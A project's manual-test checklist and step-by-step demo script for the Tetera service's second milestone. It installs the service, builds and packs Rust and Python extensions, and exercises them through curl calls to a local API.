- [ ] `cargo xtask perf` — expect every budget met or explained, the extensions' six among them, and `docs/performance/m2-baseline.md` written.
- [ ] `cargo xtask soak --minutes 20 --every 5` — expect no cycle failed, the Python worker served again each time it was killed, each series flat, and `soak: pass`.
- [ ] `cargo xtask soak --minutes 5 --every 5 --leak-node` — expect memory **grows**, near +3,400 MiB an hour, and `soak: FAIL`.
- [ ] `TETERA_PYTHON=1 cargo xtask gate milestone --cuda --python --mutants` — expect G3 to pass. About three hours.
- **Result:** see the [notes](notes/P2.08b-milestone-2-close.md#manual-test).

## Milestone 2's demo

The owner runs this on the installed service, after G3. Then P2.08b's pull request records the result and merges. It takes about 20 minutes.

**You need:** the branch `m2/p2.08b-milestone-2-close`, the GPU, uv, `jq`, port 8310 free, and the service set up as in [`packaging/linux`](../../packaging/linux/README.md). Run everything in Tetera's folder, in one terminal.

### 1. Update the service

Its file has changed, and uv must be where the service can run it.

```bash
cargo build --release -p tetera-server
sudo install -m 755 target/release/tetera-server /usr/local/bin/tetera-server
sudo install -m 644 packaging/linux/tetera.service /etc/systemd/system/tetera.service
sudo install -m 755 ~/.local/bin/uv /usr/local/bin/uv
sudo systemctl daemon-reload
sudo systemctl restart tetera
```

- [ ] `systemctl status tetera` — expect *active (running)*.

### 2. Make an extension in each language

```bash
cargo xtask ext new rust org.example.mine --into ~/tetera-demo
cargo xtask ext new python org.example.my-other --into ~/tetera-demo
(cd ~/tetera-demo/ext-mine && cargo test)
(cd ~/tetera-demo/ext-my-other && uv run pytest)
```

- [ ] Expect two tests passed, then one.

### 3. Pack and install four extensions

The two new ones, and two samples.

```bash
for e in ~/tetera-demo/ext-mine ~/tetera-demo/ext-my-other extensions/samples/rust/ext-spiral-scan extensions/samples/rust/ext-regions; do cargo xtask ext pack $e --into ~/tetera-demo/packages; done
for p in ~/tetera-demo/packages/*.tetx; do cargo xtask ext install $p; done
sudo systemctl restart tetera
```

- [ ] Expect *Installed …* four times.
- [ ] `curl -s http://127.0.0.1:8310/extensions/plan | jq -c '.[] | {id, does, why}'` — expect four times `"does":"load"`.

### 4. Paste this helper

It is for the steps that follow, in the same terminal.

```bash
T=http://127.0.0.1:8310
post() { curl -s -X POST -H 'Content-Type: application/json' -d "$2" $T/$1; }
# Calls Tetera, and shows its answer.
call() {
  local at=$(post $1 "$2" | jq -r .href) now
  until now=$(curl -s $at); jq -e '.status | IN("pending", "running") | not' <<< $now > /dev/null; do sleep 0.2; done
  jq -c '.error.detail // .output' <<< $now
}
# Starts a job, waits for it, and shows how it ended.
job() {
  local now=$(call $1 "$2") id
  id=$(jq -r '.id? // empty' <<< $now)
  [ -n "$id" ] || { echo "$now"; return; }
  until now=$(call jobs/get "{\"id\": \"$id\"}"); jq -e '.state | IN("queued", "running") | not' <<< $now > /dev/null; do sleep 0.5; done
  jq '{name, state, error, made: [.result | .. | objects | select(has("frames") and has("path")) | {id, name, frames}]}' <<< $now
}
```

### 5. Both, live

```bash
call pipeline/save_recipe '{"recipe": {"name": "demo live", "inputs": {"image": {"kind": "image", "channels": 3, "sample": "u8"}}, "nodes": [{"id": "rust", "node": "mine.gain", "params": {"gain": 0.5}, "inputs": {"image": "image"}}, {"id": "python", "node": "my_other.gain", "params": {"gain": 0.5}, "inputs": {"image": "rust.image"}}], "outputs": {"image": "python.image"}}}'
call camera/start_streaming '{}'
```

- [ ] Open <http://localhost:8310/api/v1/preview/mjpeg> and <http://localhost:8310/api/v1/preview/mjpeg?recipe=demo%20live> — expect the second to be a quarter as bright: each extension halves it.

### 6. Both, on a saved picture

```bash
call datasets/create_project '{"name": "M2 demo"}'
job capture/capture '{"project": "M2 demo", "name": "first", "kind": {"kind": "single"}}' | tee /tmp/demo.json
DATASET=$(jq -r '.made[0].id' /tmp/demo.json)
call pipeline/save_recipe '{"recipe": {"name": "demo batch", "inputs": {"raw": {"kind": "raw"}}, "nodes": [{"id": "rgb", "node": "tetera.demosaic", "inputs": {"raw": "raw"}}, {"id": "show", "node": "tetera.display", "params": {"levels": [{"black": 0, "white": 4095}]}, "inputs": {"image": "rgb.image"}}, {"id": "rust", "node": "mine.gain", "params": {"gain": 0.5}, "inputs": {"image": "show.image"}}, {"id": "python", "node": "my_other.gain", "params": {"gain": 0.5}, "inputs": {"image": "rust.image"}}], "outputs": {"image": "python.image"}}}'
job pipeline/run "{\"dataset\": \"$DATASET\", \"recipe\": \"demo batch\"}"
```

- [ ] Expect the last to say `"state": "succeeded"`, and a result *demo batch: image* made.

### 7. The spiral scan

```bash
job workflows/run '{"workflow": "samples.spiral_scan", "parameters": {"project": "M2 demo", "name": "spiral", "frames": 12}}'
```

- [ ] While it runs, about 10 s, expect the live picture to move. Then expect *succeeded*, and 12 frames.

### 8. The regions panel

First with a wrong value, then a right one.

```bash
press() { job extensions/act "{\"extension\": \"org.tetera.samples.regions\", \"panel\": \"samples.regions_panel\", \"action\": \"find\", \"values\": {\"level\": 1000, \"smallest\": $1}, \"dataset\": \"$DATASET\"}"; }
press 0
press 50 | tee /tmp/demo.json
call datasets/artifacts "{\"id\": \"$(jq -r '.made[0].id' /tmp/demo.json)\"}" | tee /tmp/artifacts.json | jq -r '.[].downloads[]'
curl -s $T$(jq -r '.[].downloads[]' /tmp/artifacts.json | grep csv) | head
```

- [ ] `press 0` — expect it refused: *`smallest` is 0, below 1*.
- [ ] `press 50` — expect *succeeded*. Then four files: a table and the boxes, each with its description.
- [ ] The last — expect the table: *region,area,x,y,mean*, and the first regions.

### 9. Take them away

```bash
for e in org.example.mine org.example.my-other; do call extensions/remove "{\"id\": \"$e\"}"; done
sudo systemctl restart tetera
curl -s http://127.0.0.1:8310/extensions/plan | jq -c '.[] | {id, does}'
rm -r ~/tetera-demo
```

- [ ] Expect the two new ones `removed`, and the two samples `load`.

- **Result:** to be recorded, after the owner's demo.
